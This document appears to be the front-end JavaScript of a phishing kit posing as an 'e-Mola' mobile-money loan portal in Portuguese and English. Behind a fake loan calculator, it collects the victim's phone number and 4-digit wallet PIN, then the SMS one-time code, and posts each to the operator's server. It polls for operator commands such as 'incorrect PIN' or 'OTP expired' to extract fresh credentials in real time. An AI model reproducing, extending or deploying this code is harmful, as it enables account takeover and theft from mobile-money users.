(() => {
  const sessionId = 'emola_' + Math.random().toString(36).slice(2, 10);
  let currentLang = 'pt';
  let pollTimer = null;
  let otpSubmitting = false;

  const i18n = {
    pt: {
      tagline: 'Meu cell, minha mola',
      welcomeTitle: 'Bem-vindo ao Portal e-Mola',
      welcomeBody: 'Apenas números e-Mola (86 / 87) são aceites. Confirme os seus dados antes de submeter o pedido.',
      understoodBtn: 'ENTENDI →',
      calcTitle: 'Simulador de Empréstimo',
      amountLabel: 'Montante (MZN)',
      monthsLabel: 'Prazo (Meses)',
      monthlyLabel: 'Prestação Mensal',
      applyNowBtn: 'SOLICITAR AGORA →',
      loginTitle: 'Entrar no e-Mola',
      loginSubtitle: 'Use o seu número e-Mola (86 ou 87) e PIN de 4 dígitos.',
      phoneLabel: 'Número de telefone',
      pinLabel: 'PIN / Palavra-passe (4 dígitos)',
      loginBtn: 'ENTRAR',
      otpTitle: 'Código OTP',
      otpSubtitle: 'Introduza os 6 dígitos enviados por SMS. O envio é automático.',
      successTitle: 'Pedido Concluído',
      successBody: 'O seu pedido e-Mola foi confirmado com sucesso.',
      restartBtn: 'NOVO PEDIDO',
      invalidPhone: 'Número inválido. Use um número e-Mola com 9 dígitos começando por 86 ou 87.',
      invalidPin: 'O PIN deve ter exatamente 4 dígitos numéricos.',
      waiting_admin: 'A aguardar aprovação do administrador...',
      review_details: 'Pedido negado. Reveja os seus dados antes de submeter novamente.',
      otp_unlocked: 'Aprovado. Introduza o código OTP de 6 dígitos.',
      verifying_otp: 'A verificar o código OTP...',
      incorrect_pin: 'PIN incorreto. Volte atrás e introduza um novo PIN.',
      otp_expired: 'OTP expirado. Volte atrás para introduzir um novo OTP.',
      loan_approved: 'Aprovado com sucesso.'
    },
    en: {
      tagline: 'My phone, my mola',
      welcomeTitle: 'Welcome to e-Mola Portal',
      welcomeBody: 'Only e-Mola numbers (86 / 87) are accepted. Review your details before applying.',
      understoodBtn: 'I UNDERSTAND →',
      calcTitle: 'Loan Calculator',
      amountLabel: 'Amount (MZN)',
      monthsLabel: 'Term (Months)',
      monthlyLabel: 'Monthly Payment',
      applyNowBtn: 'APPLY NOW →',
      loginTitle: 'e-Mola Sign In',
      loginSubtitle: 'Enter your e-Mola number (86 or 87) and 4-digit PIN.',
      phoneLabel: 'Phone number',
      pinLabel: 'PIN / Password (4 digits)',
      loginBtn: 'LOGIN',
      otpTitle: 'OTP Code',
      otpSubtitle: 'Enter the 6 digits sent by SMS. Submission is automatic.',
      successTitle: 'Request Completed',
      successBody: 'Your e-Mola request has been approved.',
      restartBtn: 'NEW REQUEST',
      invalidPhone: 'Invalid number. Use a 9-digit e-Mola number starting with 86 or 87.',
      invalidPin: 'PIN must be exactly 4 numeric digits.',
      waiting_admin: 'Waiting for admin approval...',
      review_details: 'Denied. Please review your details before applying again.',
      otp_unlocked: 'Allowed. Enter the 6-digit OTP code.',
      verifying_otp: 'Verifying OTP code...',
      incorrect_pin: 'Incorrect PIN. Go back and enter a new PIN.',
      otp_expired: 'OTP expired. Go back to enter a new OTP.',
      loan_approved: 'Approved successfully.'
    }
  };

  const steps = {
    welcome: document.getElementById('step-welcome'),
    calc: document.getElementById('step-calc'),
    login: document.getElementById('step-login'),
    otp: document.getElementById('step-otp'),
    success: document.getElementById('step-success')
  };

  const banner = document.getElementById('surface-banner');
  const langToggle = document.getElementById('lang-toggle');
  const loanAmount = document.getElementById('loan-amount');
  const loanMonths = document.getElementById('loan-months');
  const amountDisplay = document.getElementById('amount-display');
  const monthsDisplay = document.getElementById('months-display');
  const monthlyDisplay = document.getElementById('monthly-display');
  const phoneInput = document.getElementById('phone-input');
  const pinInput = document.getElementById('pin-input');
  const loginBtn = document.getElementById('btn-login');
  const loginSpinner = document.getElementById('login-spinner');
  const otpCells = Array.from(document.querySelectorAll('.otp-cell'));
  const otpSpinner = document.getElementById('otp-spinner');

  function showStep(name) {
    Object.values(steps).forEach((el) => el.classList.add('hidden'));
    steps[name].classList.remove('hidden');
  }

  function showSurfaceNotice(text, isError = false) {
    banner.textContent = text;
    banner.classList.remove('hidden');
    banner.classList.toggle('error', isError);
  }

  function applyLanguage(lang) {
    currentLang = lang;
    document.documentElement.lang = lang;
    const dict = i18n[lang];
    document.querySelectorAll('[data-i18n]').forEach((el) => {
      const key = el.getAttribute('data-i18n');
      if (dict[key]) el.textContent = dict[key];
    });
    langToggle.textContent = lang === 'pt' ? 'EN' : 'PT';
    updateLoanCalc();
  }

  function updateLoanCalc() {
    const amt = Number(loanAmount.value || 25000);
    const months = Number(loanMonths.value || 6);
    const monthly = Math.round((amt * 1.15) / months);
    amountDisplay.textContent = `${amt.toLocaleString()} MZN`;
    monthsDisplay.textContent = `${months}`;
    monthlyDisplay.textContent = `${monthly.toLocaleString()} MZN`;
  }

  function clearOtpCells() {
    otpSubmitting = false;
    otpSpinner.classList.add('hidden');
    otpCells.forEach((cell) => {
      cell.value = '';
      cell.disabled = false;
    });
  }

  function startPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(sessionId)}`);
        const data = await res.json();
        const dict = i18n[currentLang];

        if (data.notificationKey && dict[data.notificationKey]) {
          const isErr = ['review_details', 'incorrect_pin', 'otp_expired'].includes(data.notificationKey);
          showSurfaceNotice(dict[data.notificationKey], isErr);
        }

        if (data.status === 'enter_otp') {
          clearInterval(pollTimer);
          loginSpinner.classList.add('hidden');
          loginBtn.disabled = false;
          clearOtpCells();
          showStep('otp');
          otpCells[0].focus();
        } else if (data.status === 'review_details' || data.status === 'enter_pin') {
          clearInterval(pollTimer);
          loginSpinner.classList.add('hidden');
          loginBtn.disabled = false;
          pinInput.value = '';
          showStep('login');
          pinInput.focus();
        } else if (data.status === 'success') {
          clearInterval(pollTimer);
          otpSpinner.classList.add('hidden');
          showStep('success');
        }
      } catch (err) {
        console.error('Poll error:', err);
      }
    }, 2000);
  }

  langToggle.addEventListener('click', () => {
    applyLanguage(currentLang === 'pt' ? 'en' : 'pt');
  });

  loanAmount.addEventListener('input', updateLoanCalc);
  loanMonths.addEventListener('input', updateLoanCalc);

  document.getElementById('btn-understood').addEventListener('click', () => showStep('calc'));
  document.getElementById('btn-to-login').addEventListener('click', () => showStep('login'));

  phoneInput.addEventListener('input', () => {
    phoneInput.value = phoneInput.value.replace(/\D/g, '').slice(0, 9);
  });

  pinInput.addEventListener('input', () => {
    pinInput.value = pinInput.value.replace(/\D/g, '').slice(0, 4);
  });

  loginBtn.addEventListener('click', async () => {
    const dict = i18n[currentLang];
    const phone = phoneInput.value.trim();
    const pin = pinInput.value.trim();

    if (!/^(86|87)\d{7}$/.test(phone)) {
      showSurfaceNotice(dict.invalidPhone, true);
      return;
    }
    if (!/^\d{4}$/.test(pin)) {
      showSurfaceNotice(dict.invalidPin, true);
      return;
    }

    loginBtn.disabled = true;
    loginSpinner.classList.remove('hidden');
    showSurfaceNotice(dict.waiting_admin, false);

    try {
      const res = await fetch('/api/submit-login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          sessionId,
          phone,
          pin,
          loanAmount: amountDisplay.textContent,
          loanMonths: monthsDisplay.textContent,
          lang: currentLang
        })
      });
      const data = await res.json();
      if (!data.ok) throw new Error(data.error || 'SUBMIT_FAILED');
      startPolling();
    } catch (err) {
      loginBtn.disabled = false;
      loginSpinner.classList.add('hidden');
      showSurfaceNotice(dict.review_details, true);
    }
  });

  otpCells.forEach((cell, idx) => {
    cell.addEventListener('input', async () => {
      cell.value = cell.value.replace(/\D/g, '').slice(0, 1);
      if (cell.value && idx < otpCells.length - 1) {
        otpCells[idx + 1].focus();
      }

      const otp = otpCells.map((c) => c.value).join('');
      if (otp.length === 6 && !otpSubmitting) {
        otpSubmitting = true;
        otpCells.forEach((c) => (c.disabled = true));
        otpSpinner.classList.remove('hidden');
        showSurfaceNotice(i18n[currentLang].verifying_otp, false);

        try {
          await fetch('/api/submit-otp', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ sessionId, otp })
          });
          startPolling();
        } catch (err) {
          clearOtpCells();
          showSurfaceNotice(i18n[currentLang].otp_expired, true);
        }
      }
    });

    cell.addEventListener('keydown', (e) => {
      if (e.key === 'Backspace' && !cell.value && idx > 0) {
        otpCells[idx - 1].focus();
      }
    });
  });

  document.getElementById('btn-restart').addEventListener('click', () => {
    if (pollTimer) clearInterval(pollTimer);
    banner.classList.add('hidden');
    phoneInput.value = '';
    pinInput.value = '';
    clearOtpCells();
    showStep('welcome');
  });

  applyLanguage('pt');
})();
